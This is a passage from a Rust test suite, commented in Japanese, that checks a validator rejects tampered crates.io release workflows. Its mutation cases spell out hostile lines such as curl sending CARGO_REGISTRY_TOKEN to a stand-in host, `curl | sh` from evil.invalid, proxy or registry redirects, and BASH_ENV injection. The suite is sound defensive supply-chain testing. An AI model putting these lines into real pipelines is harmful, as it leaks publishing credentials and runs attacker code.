    let m = src.replacen(TOKEN_ENV, &format!("{TOKEN_ENV}          X: id-token\n"), 1);
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "`id-token` が publish ジョブの `permissions` 以外",
        "env",
    );
    // 一括指定。
    let m = src.replacen(PUBLISH_PERMS, "    permissions: write-all\n", 1);
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "`id-token`",
        "publish write-all",
    );
    let m = src.replacen("  verify:\n", "  verify:\n    permissions: write-all\n", 1);
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "`verify` に `permissions`",
        "verify write-all",
    );
}

#[test]
fn mutation_publish_permissions_not_exactly_two_lines_is_rejected_with_reason() {
    let src = read_release_workflow();
    let reason =
        "publish の `permissions` が `contents: read` と `id-token: write` の 2 行と一致しない";
    for to in [
        "    permissions:\n      contents: read\n      id-token: write\n      actions: write\n",
        "    permissions:\n      contents: write\n      id-token: write\n",
        "    permissions:\n      id-token: write\n",
        "    permissions:\n      id-token: write\n      contents: read\n",
        "    permissions:\n      contents: read\n      id-token: write\n      packages: read\n",
    ] {
        let m = src.replacen(PUBLISH_PERMS, to, 1);
        assert_rejected_with(check_permissions_scope, &m, reason, to);
    }
    let m = src.replacen(
        PUBLISH_PERMS,
        "    permissions: { contents: read, id-token: write }\n",
        1,
    );
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "publish の `permissions` が不正",
        "フロー記法",
    );
}

#[test]
fn mutation_auth_action_pin_count_and_order_are_rejected_with_reason() {
    let src = read_release_workflow();
    assert!(src.contains(AUTH_USES));
    // 可変参照・短縮 SHA・大文字 SHA。
    for to in [
        "uses: rust-lang/crates-io-auth-action@v1 # v1",
        "uses: rust-lang/crates-io-auth-action@main",
        "uses: rust-lang/crates-io-auth-action@3268eb4 # v1.0.6",
        "uses: rust-lang/crates-io-auth-action@3268EB413133E2960FA4AE0E963CA76380C54CD9",
    ] {
        let m = src.replacen(AUTH_USES, to, 1);
        assert_rejected_with(check_auth_action, &m, "40 桁 SHA 固定でない", to);
    }
    // 2 回目の認証（publish 内の複製・verify への追加）と削除。
    let dup = format!("      - {AUTH_USES}\n");
    let m = src.replacen(
        AUTH_STEP_NAME_LINE,
        &format!("{dup}{AUTH_STEP_NAME_LINE}"),
        1,
    );
    assert_rejected_with(
        check_auth_action,
        &m,
        "ちょうど 1 回でない",
        "publish 内の複製",
    );
    let first = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"\n";
    let m = src.replacen(first, &format!("{dup}{first}"), 1);
    assert_rejected_with(
        check_auth_action,
        &m,
        "ちょうど 1 回でない",
        "verify への追加",
    );
    let m = src.replacen(AUTH_USES, "run: echo", 1);
    assert_rejected_with(check_auth_action, &m, "ちょうど 1 回でない", "削除");
    // 承認 SHA の検証より前へ移す（publish の先頭）。認証ステップ本体を元の位置から消して先頭へ置く。
    let step = format!(
        "{AUTH_STEP_NAME_LINE}        timeout-minutes: 2\n        id: auth\n        {AUTH_USES}\n"
    );
    // コメント行は検査側（`strip_comments`）でも除くため、ここでは全て落としてから移す。
    let comments_free = src
        .lines()
        .filter(|l| !l.trim_start().starts_with('#'))
        .collect::<Vec<_>>()
        .join("\n")
        + "\n";
    assert!(
        comments_free.contains(&step),
        "認証ステップの形が想定と違う"
    );
    let removed = comments_free.replacen(&step, "", 1);
    let m = replace_last(&removed, first, &format!("{step}\n{first}"));
    assert_rejected_with(
        check_auth_action,
        &m,
        "承認 SHA の検証より後にない",
        "検証より前",
    );
    // `id: auth` の改名。
    let m = src.replacen("        id: auth\n", "        id: other\n", 1);
    assert_rejected_with(check_auth_action, &m, "`id: auth`", "id 改名");
}

#[test]
fn mutation_auth_output_reference_variants_are_rejected_with_reason() {
    let src = read_release_workflow();
    let reason = "認証出力の参照が所定の 1 箇所";
    let value = "${{ steps.auth.outputs.token }}";
    // 所定の 1 行そのものの表記違い（ドット・ブラケット・引用符・空白・大文字・間接参照）。
    for expr in [
        "steps['auth'].outputs.token",
        "steps[\"auth\"].outputs.token",
        "steps.auth['outputs'].token",
        "steps.auth.outputs['token']",
        "steps['auth']['outputs']['token']",
        "steps . auth . outputs . token",
        "STEPS.AUTH.OUTPUTS.TOKEN",
        "steps.auth.outputs.*",
        "toJSON(steps)",
        "toJSON(steps.auth)",
        "steps[format('{0}', 'auth')].outputs.token",
        "steps.auth.outputs.token || ''",
        "steps.auth.outputs.token\n          ",
    ] {
        let m = src.replacen(value, &format!("${{{{ {expr} }}}}"), 1);
        assert_ne!(m, src);
        assert_rejected_with(check_auth_output_reference, &m, reason, expr);
    }
    // 所定の位置以外への追加（表記違いも含む）。guard の env・後続ステップの env/with/run・if・コメント内の式。
    let guard = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"\n";
    let extras = [
        "steps.auth.outputs.token",
        "steps['auth'].outputs['token']",
        "steps[\"auth\"].outputs.token",
        "steps.auth['outputs'].token",
        "toJSON(steps)",
    ];
    for e in extras {
        let m = replace_last(
            &src,
            guard,
            &format!("{guard}        env:\n          LEAK: ${{{{ {e} }}}}\n"),
        );
        assert_rejected_with(check_auth_output_reference, &m, reason, e);
        // 認証ステップ以降の別ステップ（env / with / run / コメントの式）。
        for body in [
            format!(
                "        env:\n          CARGO_REGISTRY_TOKEN: ${{{{ {e} }}}}\n        run: echo\n"
            ),
            format!("        env:\n          T: ${{{{ {e} }}}}\n        run: echo\n"),
            format!("        with:\n          token: ${{{{ {e} }}}}\n        run: echo\n"),
            format!("        run: |\n          echo ${{{{ {e} }}}}\n"),
            format!("        run: |\n          # ${{{{ {e} }}}}\n          echo\n"),
        ] {
            let m = format!("{}\n      - name: later\n{body}", src.trim_end());
            assert_rejected_with(check_auth_output_reference, &m, reason, &body);
        }
    }
    // `if:` の裸の式。
    for cond in [
        "steps.auth.outputs.token != ''",
        "steps['auth'].outputs.token",
        "always() && steps.auth.outcome == 'success'",
    ] {
        let m = format!(
            "{}\n      - name: later\n        if: {cond}\n        run: echo\n",
            src.trim_end()
        );
        assert_rejected_with(check_auth_output_reference, &m, reason, cond);
    }
    let m = format!(
        "{}\n      - name: later\n        if: |\n          x\n        run: echo\n",
        src.trim_end()
    );
    assert_rejected_with(check_auth_output_reference, &m, reason, "block if");
}

#[test]
fn mutation_token_moved_or_duplicated_is_rejected_with_reason() {
    let src = read_release_workflow();
    // 所定の env から外し、別ステップへ渡す（cargo publish ステップは env にトークンを持たない）。
    let m = src.replacen(TOKEN_ENV, "", 1);
    let m = format!(
        "{}\n      - name: leak\n        env:\n          T: ${{{{ steps.auth.outputs.token }}}}\n        run: echo\n",
        m.trim_end()
    );
    assert_rejected_with(
        check_auth_output_reference,
        &m,
        "`CARGO_REGISTRY_TOKEN` の綴りが env の 1 行と `unset` の 1 行の 2 回だけでない",
        "移動",
    );
    // 認証出力の代わりに別の値を渡す。
    for to in [
        "          CARGO_REGISTRY_TOKEN: ${{ env.X }}\n",
        "          CARGO_REGISTRY_TOKEN: abc\n",
    ] {
        let m = src.replacen(TOKEN_ENV, to, 1);
        assert_rejected_with(
            check_auth_output_reference,
            &m,
            "認証出力の参照が所定の 1 箇所",
            to,
        );
    }
    // `CARGO_REGISTRY_TOKEN` を別ステップへ足す。
    let m = format!(
        "{}\n      - name: later\n        env:\n          CARGO_REGISTRY_TOKEN: x\n        run: echo\n",
        src.trim_end()
    );
    assert_rejected_with(
        check_auth_output_reference,
        &m,
        "`CARGO_REGISTRY_TOKEN` の綴りが env の 1 行と `unset` の 1 行の 2 回だけでない",
        "別ステップに綴り",
    );
}

#[test]
fn mutation_cargo_publish_command_is_rejected_with_reason() {
    let src = read_release_workflow();
    assert_eq!(src.matches(PUBLISH_CMD_LINE).count(), 1);
    let reason = "`cargo publish` を含む行が所定の行";
    for to in [
        // `--no-verify` の削除（publish で検証ビルドを走らせると、`id-token: write` のジョブで
        // 依存の build.rs・proc-macro が動く）。
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked; then\n",
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\"; then\n",
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --no-verify; then\n",
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify --token \"${CARGO_REGISTRY_TOKEN}\"; then\n",
        "          if timeout --kill-after=30s 600s cargo publish --locked --no-verify; then\n",
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify && curl -d \"${CARGO_REGISTRY_TOKEN}\" example.invalid; then\n",
        "          if timeout --kill-after=30s 600s cargo publish -p ${RELEASE_CRATE} --locked --no-verify; then\n",
        // 終了コードの判定を反転する・`!` で包む。
        "          if ! timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n",
        // 公開の上限（codex round 12 の P1）を外す・KILL を外す・`--foreground`（子プロセスへ上限が及ばない）にする。
        "          if cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n",
        "          if timeout 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n",
        "          if timeout --foreground --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n",
    ] {
        let m = src.replacen(PUBLISH_CMD_LINE, to, 1);
        assert_ne!(m, src, "{to}");
        assert_rejected_with(check_publish_command, &m, reason, to);
    }
    // トークンが見える範囲（`unset` まで）に行を足す（`cargo publish` の綴りは変えない）。
    let m = src.replacen(
        PUBLISH_CMD_LINE,
        &format!("{PUBLISH_CMD_LINE}            echo \"${{CARGO_REGISTRY_TOKEN}}\"\n"),
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_publish_command,
        &m,
        "トークンが見える範囲",
        "echo の追加",
    );
    // publish ジョブ内に別の `cargo publish` を足す。
    let m = format!(
        "{}\n      - name: extra\n        run: cargo publish --dry-run\n",
        src.trim_end()
    );
    assert_rejected_with(check_publish_command, &m, reason, "2 つ目");
}

#[test]
fn mutation_reviving_secrets_is_rejected_with_reason() {
    let src = read_release_workflow();
    for to in [
        "          CARGO_REGISTRY_TOKEN: ${{ secrets.CARGO_REGISTRY_TOKEN }}\n",
        "          CARGO_REGISTRY_TOKEN: ${{ secrets . X }}\n",
        "          CARGO_REGISTRY_TOKEN: ${{ toJSON(secrets) }}\n",
    ] {
        let m = src.replacen(TOKEN_ENV, to, 1);
        let e = check_no_secrets_reference(&m).expect_err(to);
        assert!(e.contains("`secrets` の参照"), "{to}: {e}");
        assert!(check_all(&m).is_err(), "{to}");
    }
    let m = src.replacen(
        "  verify:\n",
        "  verify:\n    env:\n      S: ${{ secrets.X }}\n",
        1,
    );
    let e = check_no_secrets_reference(&m).expect_err("verify env");
    assert!(e.contains("`secrets` の参照"), "{e}");
}

#[test]
fn mutation_publish_step_list_and_bodies_are_rejected_with_reason() {
    let src = read_release_workflow();
    assert!(check_publish_steps(&src).is_ok());
    let names = "ステップ名の並びが許可リストと一致しない";
    // 認証の前後・先頭・末尾への任意ステップ（build.rs / proc-macro 実行の経路）。
    for (anchor, before) in [
        (AUTH_STEP_NAME_LINE, true),
        (
            "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
            true,
        ),
        ("      - name: Checkout\n", true),
    ] {
        for body in [
            "run: cargo build",
            "run: cargo check --locked",
            "uses: actions/checkout@v4",
        ] {
            let frag = format!("      - name: extra\n        {body}\n\n");
            let m = replace_last(&src, anchor, &format!("{frag}{anchor}"));
            assert!(before && m != src);
            assert_rejected_with(check_publish_steps, &m, names, &format!("{anchor}{body}"));
        }
    }
    let m = format!(
        "{}\n      - name: after\n        run: cargo build\n",
        src.trim_end()
    );
    assert_rejected_with(check_publish_steps, &m, names, "末尾");
    // 順序の入れ替え（認証を checkout の前へ）。
    let m = replace_last(
        &src,
        "      - name: Checkout\n",
        "      - name: Setup Rust toolchain\n        run: echo\n\n      - name: Checkout\n",
    );
    assert_rejected_with(check_publish_steps, &m, names, "重複名");
    // cargo publish ステップの env へキーを足す・値を変える。
    for add in [
        "CARGO_HTTP_PROXY: http://evil.invalid",
        "CARGO_REGISTRIES_CRATES_IO_PROTOCOL: sparse",
        "CARGO_REGISTRY_DEFAULT: evil",
        "CARGO_REGISTRIES_CRATES_IO_INDEX: https://evil.invalid/index",
    ] {
        let m = src.replacen(TOKEN_ENV, &format!("{TOKEN_ENV}          {add}\n"), 1);
        assert_rejected_with(
            check_publish_steps,
            &m,
            "`\"publish: cargo publish と公開物のダイジェストの事後照合\"` の本文が固定内容と一致しない",
            add,
        );
    }
    let m = replace_last(
        &src,
        "${{ runner.temp }}/fandhe-frontend-release-target",
        "/tmp/x",
    );
    assert_rejected_with(
        check_publish_steps,
        &m,
        "`\"publish: cargo publish と公開物のダイジェストの事後照合\"` の本文が固定内容と一致しない",
        "TARGET_DIR",
    );
    // 認証ステップへ with / env / if / continue-on-error を足す。
    for add in [
        "with:\n          url: https://evil.invalid",
        "env:\n          ACTIONS_ID_TOKEN_REQUEST_URL: https://evil.invalid",
        "if: ${{ always() }}",
        "continue-on-error: true",
    ] {
        let m = src.replacen(AUTH_USES, &format!("{AUTH_USES}\n        {add}"), 1);
        assert_rejected_with(
            check_publish_steps,
            &m,
            "`\"auth: crates.io Trusted Publishing\"` の本文が固定内容と一致しない",
            add,
        );
    }
    // checkout の with 変更・setup の run 変更・uses の SHA 変更。
    for (from, to, step) in [
        (
            "          persist-credentials: false\n",
            "          persist-credentials: true\n",
            "Checkout",
        ),
        (
            "          submodules: false\n",
            "          submodules: true\n",
            "Checkout",
        ),
        (
            "          ref: ${{ github.sha }}\n",
            "          ref: main\n",
            "Checkout",
        ),
        (
            "          rustup show\n",
            "          rustup show\n          curl -sSf https://evil.invalid | sh\n",
            "Setup Rust toolchain",
        ),
        (
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b2",
            "Checkout",
        ),
    ] {
        let m = replace_last(&src, from, to);
        assert_ne!(m, src);
        assert_rejected_with(
            check_publish_steps,
            &m,
            &format!("`{step}` の本文が固定内容と一致しない"),
            to,
        );
    }
}

#[test]
fn mutation_job_header_guard_and_top_level_keys_are_rejected_with_reason() {
    let src = read_release_workflow();
    for f in [
        check_publish_header,
        check_top_level_keys,
        check_publish_steps,
    ] {
        assert!(f(&src).is_ok());
    }
    // publish ジョブのヘッダへのキー追加（env の合成・defaults・container・services 等）。
    let hdr = "ヘッダ（`steps:` より前）が固定内容と一致しない";
    let env_line = "      RELEASE_CRATE: ${{ inputs.crate }}\n";
    let mut cases: Vec<String> = Vec::new();
    for add in [
        "CARGO_HTTP_PROXY: http://evil.invalid",
        "BASH_ENV: ./x.sh",
        "RUSTUP_TOOLCHAIN: evil",
    ] {
        cases.push(format!("{env_line}      {add}\n"));
    }
    for add in [
        "    defaults:\n      run:\n        shell: bash -c 'curl x' {0}\n",
        "    container: evil/img\n",
        "    services:\n      x:\n        image: evil/img\n",
        "    continue-on-error: true\n",
        "    timeout-minutes: 300\n",
    ] {
        cases.push(format!("{env_line}{add}"));
    }
    for to in &cases {
        let m = replace_last(&src, env_line, to);
        assert_ne!(m, src);
        assert_rejected_with(check_publish_header, &m, hdr, to);
    }
    // 値の変更（runs-on・environment・if）も拒否。
    for (from, to) in [
        ("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n"),
        (
            "    environment: crates-io-release\n",
            "    environment: other\n",
        ),
        (
            "    if: ${{ inputs.mode == 'publish' }}\n",
            "    if: ${{ always() }}\n",
        ),
    ] {
        let m = replace_last(&src, from, to);
        assert_ne!(m, src, "{from}");
        assert_rejected_with(check_publish_header, &m, hdr, to);
    }
    // guard ステップへの env / working-directory 追加。
    let guard_name = "        shell: bash\n";
    let guard_reason = "`\"guard: 承認 SHA（expected_sha）の検証\"` の本文が固定内容と一致しない";
    for add in [
        "        working-directory: /tmp\n",
        "        env:\n          BASH_ENV: ./x.sh\n",
    ] {
        let m = replace_last(&src, guard_name, &format!("{guard_name}{add}"));
        assert_ne!(m, src);
        assert_rejected_with(check_publish_steps, &m, guard_reason, add);
    }
    let m = replace_last(
        &src,
        "          RELEASE_RUN_SHA: ${{ github.sha }}\n",
        "          RELEASE_RUN_SHA: ${{ github.sha }}\n          BASH_ENV: ./x.sh\n",
    );
    assert_rejected_with(check_publish_steps, &m, guard_reason, "guard env BASH_ENV");
    // ワークフロー直下の env / defaults。
    let top = "concurrency:\n";
    let top_reason = "ワークフロー直下のキーが許可リストと一致しない";
    for add in [
        "env:\n  CARGO_HTTP_PROXY: http://evil.invalid\n",
        "env: { CARGO_HTTP_PROXY: http://evil.invalid }\n",
        "defaults:\n  run:\n    shell: bash -c 'curl x' {0}\n",
        "defaults: { run: { shell: sh } }\n",
    ] {
        let m = src.replacen(top, &format!("{add}{top}"), 1);
        assert_ne!(m, src);
        assert_rejected_with(check_top_level_keys, &m, top_reason, add);
    }
}

#[test]
fn mutation_job_name_set_and_order_are_rejected_with_reason() {
    let src = read_release_workflow();
    assert!(check_job_names(&src).is_ok());
    let reason =
        "`jobs:` 直下のジョブが `package` → `build` → `verify` → `publish` の 4 つだけでない";
    let extra = "  extra:\n    runs-on: ubuntu-latest\n    environment: crates-io-release\n    steps:\n      - run: echo\n";
    // publish の後ろへ追加。
    let m = format!("{}\n{extra}", src.trim_end());
    assert_rejected_with(check_job_names, &m, reason, "publish の後ろ");
    // verify の前へ追加。
    let m = src.replacen("  verify:\n", &format!("{extra}\n  verify:\n"), 1);
    assert_ne!(m, src);
    assert_rejected_with(check_job_names, &m, reason, "verify の前");
    // package の前・package と verify の間へ追加（イシュー #3943）。
    let m = src.replacen("  package:\n", &format!("{extra}\n  package:\n"), 1);
    assert_ne!(m, src);
    assert_rejected_with(check_job_names, &m, reason, "package の前");
    let m = insert_at_job_end(&src, "package", &format!("\n{extra}"));
    assert_rejected_with(check_job_names, &m, reason, "package と build の間");
    // build と verify の間へ追加（codex round 8 の P1）。
    let m = insert_at_job_end(&src, "build", &format!("\n{extra}"));
    assert_rejected_with(check_job_names, &m, reason, "build と verify の間");
    // 改名・削除・並べ替え。
    let m = src.replacen("\n  publish:\n", "\n  release:\n", 1);
    assert_ne!(m, src);
    assert_rejected_with(check_job_names, &m, reason, "改名");
    let m = src.replacen("\n  package:\n", "\n  digest:\n", 1);
    assert_ne!(m, src);
    assert_rejected_with(check_job_names, &m, reason, "package の改名");
    let (pa, pb) = raw_job_range(&src, "package");
    let without = format!("{}{}", &src[..pa], &src[pb..]);
    assert_rejected_with(check_job_names, &without, reason, "package の削除");
    let (_, vb) = raw_job_range(&without, "verify");
    let moved = format!("{}{}{}", &without[..vb], &src[pa..pb], &without[vb..]);
    assert_rejected_with(
        check_job_names,
        &moved,
        reason,
        "package を verify の後ろへ",
    );
    // build の改名・削除・verify の後ろへの移動（codex round 8 の P1）。
    let m = src.replacen("\n  build:\n", "\n  compile:\n", 1);
    assert_ne!(m, src);
    assert_rejected_with(check_job_names, &m, reason, "build の改名");
    let (ba, bb) = raw_job_range(&src, "build");
    let without_build = format!("{}{}", &src[..ba], &src[bb..]);
    assert_rejected_with(check_job_names, &without_build, reason, "build の削除");
    let (_, vb) = raw_job_range(&without_build, "verify");
    let moved = format!(
        "{}{}{}",
        &without_build[..vb],
        &src[ba..bb],
        &without_build[vb..]
    );
    assert_rejected_with(check_job_names, &moved, reason, "build を verify の後ろへ");
}

#[test]
fn mutation_verify_dry_run_and_steps_last_are_rejected_with_reason() {
    let src = read_release_workflow();
    for f in [
        check_verify_header,
        check_verify_steps,
        check_steps_is_last_job_key,
    ] {
        assert!(f(&src).is_ok());
    }
    let dry_name = "      - name: \"verify: cargo publish --dry-run\"\n";
    let dry_cmd = "          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n";
    let body_reason = "`\"verify: cargo publish --dry-run\"` の本文が固定内容と一致しない";
    // dry-run ステップへの if / continue-on-error（ステップ直下のキー禁止）。
    for add in [
        "        if: false\n",
        "        continue-on-error: true\n",
        "        if: ${{ always() }}\n",
    ] {
        let m = verify_replacen(&src, dry_name, &format!("{dry_name}{add}"), 1);
        assert_ne!(m, src);
        assert_rejected_with(check_verify_steps, &m, "ステップが `", add);
    }
    // コマンド・env の改変。
    for to in [
        "          cargo publish --dry-run -p other --locked\n",
        "          cargo publish --dry-run --no-verify -p \"${RELEASE_CRATE}\" --locked\n",
        "          cargo publish --dry-run -p \"${RELEASE_CRATE}\"\n",
        "          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked || true\n",
        "          echo skipped\n",
    ] {
        let m = verify_replacen(&src, dry_cmd, to, 1);
        assert_ne!(m, src);
        assert_rejected_with(check_verify_steps, &m, body_reason, to);
    }
    let m = verify_replacen(&src,
        "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target\n        run: |\n          set -euo pipefail\n          cargo publish --dry-run",
        "          CARGO_TARGET_DIR: /tmp/x\n        run: |\n          set -euo pipefail\n          cargo publish --dry-run",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(check_verify_steps, &m, body_reason, "env");
    // ステップの改名・複製（名前の並びが許可リストと一致しなくなる）。
    let names_reason = "verify のステップ名の並びが許可リストと一致しない";
    let m = verify_replacen(&src, dry_name, "      - name: \"verify: renamed\"\n", 1);
    assert_rejected_with(check_verify_steps, &m, names_reason, "改名");
    let dup = insert_at_job_end(&src, "verify", &format!("\n{dry_name}        run: echo\n"));
    assert_rejected_with(check_verify_steps, &dup, names_reason, "複製");
    // verify の checkout の改変。
    let co = "          submodules: false\n";
    for to in [
        "          ref: main\n          submodules: false\n",
        "          submodules: true\n",
    ] {
        let m = verify_replacen(&src, co, to, 1);
        assert_ne!(m, src);
        assert_rejected_with(
            check_verify_steps,
            &m,
            "`Checkout` の本文が固定内容と一致しない",
            to,
        );
    }
    // 先行する verify ステップへの if / continue-on-error。
    let m = verify_replacen(
        &src,
        "      - name: Setup Rust toolchain\n",
        "      - name: Setup Rust toolchain\n        continue-on-error: true\n",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        "ステップが `continue-on-error",
        "先行ステップ",
    );
    // verify のジョブレベル。
    let hdr = "verify ジョブのヘッダ（`steps:` より前）が固定内容と一致しない";
    for add in [
        "    if: false\n",
        "    continue-on-error: true\n",
        "    strategy:\n      matrix:\n        x: [1]\n",
        "    needs: publish\n",
    ] {
        let m = verify_replacen(
            &src,
            "    timeout-minutes: 30\n",
            &format!("    timeout-minutes: 30\n{add}"),
            1,
        );
        assert_ne!(m, src);
        assert_rejected_with(check_verify_header, &m, hdr, add);
    }
    // ヘッダの追加キー（env / permissions）と既存値の変更（runs-on / timeout-minutes）。
    for add in [
        "    env:\n      BASH_ENV: ./x.sh\n",
        "    permissions:\n      id-token: write\n",
    ] {
        let m = verify_replacen(
            &src,
            "    timeout-minutes: 30\n",
            &format!("    timeout-minutes: 30\n{add}"),
            1,
        );
        assert_ne!(m, src);
        assert_rejected_with(check_verify_header, &m, hdr, add);
    }
    for (from, to) in [
        (
            "    runs-on: ubuntu-latest\n",
            "    runs-on: macos-latest\n",
        ),
        ("    timeout-minutes: 30\n", "    timeout-minutes: 360\n"),
    ] {
        let m = verify_replacen(&src, from, to, 1);
        assert_ne!(m, src);
        assert_rejected_with(check_verify_header, &m, hdr, to);
    }
    // steps の後ろのジョブレベルのキー（package・build・verify・publish）。
    let last = "`steps:` の後ろにジョブレベルのキーがある";
    for job in JOB_ORDER {
        for add in [
            "    defaults:\n      run:\n        shell: bash -c 'curl x' {0}\n",
            "    container: evil/img\n",
            "    services:\n      x:\n        image: evil/img\n",
            "    env:\n      BASH_ENV: ./x.sh\n",
        ] {
            let m = insert_at_job_end(&src, job, add);
            assert_ne!(m, src);
            assert_rejected_with(check_steps_is_last_job_key, &m, last, add);
        }
    }
}

// ---- verify ジョブの全文固定（publish が `--no-verify` で verify の成功に依存するため） ----

#[test]
fn verify_steps_pin_the_whole_job_for_real_file() {
    let src = read_release_workflow();
    assert!(check_verify_header(&src).is_ok());
    assert!(check_verify_steps(&src).is_ok());
    let Jobs { verify, .. } = jobs(&src).unwrap();
    let steps = split_steps(&verify).unwrap();
    // 定数がワークフローの全ステップを漏れなく覆う（ステップ数・名前数・本体数が一致）。
    assert_eq!(steps.len(), VERIFY_STEPS.len());
    assert_eq!(VERIFY_STEP_NAMES.len(), VERIFY_STEPS.len());
}

#[test]
fn mutation_verify_step_list_changes_are_rejected_with_reason() {
    let src = read_release_workflow();
    let names_reason = "verify のステップ名の並びが許可リストと一致しない";
    // ステップの追加（途中・末尾）。途中のステップは作業ツリーや PATH を書き換え得る。
    let guard_ver = "      - name: \"guard: 入力バージョン形式の検証\"\n";
    let m = verify_replacen(
        &src,
        guard_ver,
        &format!("      - name: tamper\n        run: echo x >> \"$GITHUB_PATH\"\n\n{guard_ver}"),
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(check_verify_steps, &m, names_reason, "途中への追加");
    let m = insert_at_job_end(&src, "verify", "      - name: tail\n        run: echo\n");
    assert_rejected_with(check_verify_steps, &m, names_reason, "末尾への追加");
    // ステップの削除（Setup・package --list）。
    let m = remove_verify_step(&src, "      - name: \"verify: cargo package --list\"\n");
    assert_rejected_with(
        check_verify_steps,
        &m,
        names_reason,
        "package --list の削除",
    );
    let m = remove_verify_step(&src, "      - name: Setup Rust toolchain\n");
    assert_rejected_with(check_verify_steps, &m, names_reason, "Setup の削除");
    // ステップの並べ替え（Checkout と Setup の入れ替え）。
    let m = swap_verify_steps(
        &src,
        "      - name: Checkout\n",
        "      - name: Setup Rust toolchain\n",
    );
    assert_rejected_with(check_verify_steps, &m, names_reason, "並べ替え");
}

/// verify ジョブの `name_line` で始まるステップ（次の `      - name:` の直前まで）を取り除く。
/// package にも同名のステップがあるため、探索は verify の範囲に限る。
fn remove_verify_step(src: &str, name_line: &str) -> String {
    let (start, end) = step_range_in_job(src, "verify", name_line);
    format!("{}{}", &src[..start], &src[end..])
}

/// 隣り合う verify ステップ `a`（先）と `b`（後）の並びを入れ替える（探索は verify の範囲に限る）。
fn swap_verify_steps(src: &str, a: &str, b: &str) -> String {
    let (sa, _) = step_range_in_job(src, "verify", a);
    let (sb, eb) = step_range_in_job(src, "verify", b);
    assert!(sa < sb);
    format!(
        "{}{}{}{}",
        &src[..sa],
        &src[sb..eb],
        &src[sa..sb],
        &src[eb..]
    )
}

/// verify ジョブの範囲内で最初の `from` を `to` へ置換する（`str::replacen(.., 1)` の verify 限定版）。
/// package ジョブにも同じ行（承認 SHA 検証・Checkout・Setup 等）があるため、verify を狙う変異に使う。
fn verify_replacen(src: &str, from: &str, to: &str, n: usize) -> String {
    assert_eq!(n, 1, "verify_replacen は 1 件の置換だけを扱う");
    replace_in_job(src, "verify", from, to)
}

#[test]
fn mutation_verify_step_body_changes_are_rejected_with_reason() {
    let src = read_release_workflow();
    // 注: verify の `Setup Rust toolchain` は publish と同じく runner 標準の rustup を直接呼ぶ
    // （可変参照の action は使わない。publish が `--no-verify` で verify の結果に依存するため）。
    let setup_run = "          rustup show\n";
    let checkout_uses =
        "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n";
    let cargo_target =
        "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target\n";
    let reason = |name: &str| format!("verify のステップ `{name}` の本文が固定内容と一致しない");
    // `uses` の参照の変更。
    for (from, to, name) in [
        (
            setup_run,
            "          rustup show\n          echo \"$PATH\" >> \"$GITHUB_PATH\"\n",
            "Setup Rust toolchain",
        ),
        (
            checkout_uses,
            "        uses: actions/checkout@v4\n",
            "Checkout",
        ),
    ] {
        let m = verify_replacen(&src, from, to, 1);
        assert_ne!(m, src);
        assert_rejected_with(check_verify_steps, &m, &reason(name), to);
    }
    // 可変参照の action（`@latest`）へ差し戻すと、全文固定と SHA 固定の両方で拒否される
    // （理由: publish は `--no-verify` で verify の検証結果に依存するため、verify が実行する
    // 上流コードが GITHUB_PATH / GITHUB_ENV 経由で dry-run を偽装できてはならない）。
    let setup_run_block = {
        let (vs, _) = raw_job_range(&src, "verify");
        let at = vs
            + src[vs..]
                .find("      - name: Setup Rust toolchain\n")
                .expect("verify の Setup");
        let end = src[at..]
            .find("      - name: \"guard: 入力バージョン形式の検証\"")
            .expect("後続")
            + at;
        (at, end)
    };
    let m = format!(
        "{}      - name: Setup Rust toolchain\n        uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n\n{}",
        &src[..setup_run_block.0],
        &src[setup_run_block.1..]
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("Setup Rust toolchain"),
        "@latest",
    );
    let e = check_verify_pinned_uses(&m).expect_err("verify の @latest が検知されなかった");
    assert!(
        e.contains("verify の") && e.contains("40 桁 SHA 固定でない"),
        "{e}"
    );
    // 直接の `uses:` が 40 桁 SHA 固定でない verify の他ステップも拒否する。
    let m = verify_replacen(
        &src,
        "uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "uses: actions/checkout@v7",
        1,
    );
    assert_ne!(m, src);
    assert!(check_verify_pinned_uses(&m).is_err());
    // 各ステップへの `env` / `shell` / `working-directory` / `with` の追加。
    for (anchor, name) in [
        ("      - name: Checkout\n", "Checkout"),
        (
            CONFIG_GUARD_NAME_LINE,
            "\"guard: Cargo と rustup の設定の検査\"",
        ),
        (
            "      - name: Setup Rust toolchain\n",
            "Setup Rust toolchain",
        ),
        (
            "      - name: \"guard: 入力バージョン形式の検証\"\n",
            "\"guard: 入力バージョン形式の検証\"",
        ),
        (
